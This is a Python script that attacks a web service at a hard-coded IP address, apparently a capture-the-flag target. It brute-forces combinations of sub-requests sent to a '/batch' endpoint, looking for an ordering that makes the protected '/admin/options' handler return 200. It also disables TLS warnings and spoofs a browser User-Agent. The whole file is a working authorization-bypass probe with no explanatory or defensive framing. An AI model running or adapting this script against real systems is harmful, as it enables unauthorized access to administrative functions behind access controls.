# -*- coding: utf-8 -*-
"""Map request->handler pairing; hunt for a pairing that returns 200 for admin/options."""
import itertools, json, requests, urllib3
urllib3.disable_warnings()
BASE = "http://110.42.47.164:32092"
API = "/lp-json/lp/v2"
S = requests.Session()
S.headers.update({"User-Agent": "Mozilla/5.0", "Content-Type": "application/json"})

PATHS = {
    "P": API + "/ping?echo=P",
    "Q": API + "/ping?echo=Q",
    "S": API + "/archive?year=2026",   # 6 rows
    "T": API + "/search?q=zzz",        # 0 rows
    "A": API + "/admin/options",
    "B": API + "/admin/stats",
    "X": "nope",                        # parse fail
}


def call(seq):
    try:
        r = S.post(BASE + API + "/batch", json={"requests": [{"path": PATHS[c]} for c in seq]}, timeout=25)
        j = r.json()
    except Exception as e:
        return ["EXC"]
    out = []
    for it in j.get("responses", []):
        b, st = it.get("body"), it.get("status")
        tag = str(st)
        if isinstance(b, dict):
            tag += ":" + str(b.get("message"))[:12]
        elif isinstance(b, list):
            tag += ":list%d" % len(b)
        out.append(tag)
    return out


print("seq -> per-index status")
for n in (2, 3):
    for seq in itertools.product("PQSTABX", repeat=n):
        res = call(seq)
        flag = "  <<< 200 ADMIN?" if any(r.startswith("200") and "options" in str(r) for r in res) else ""
        print("".join(seq), "|", "  ".join(res), flag)
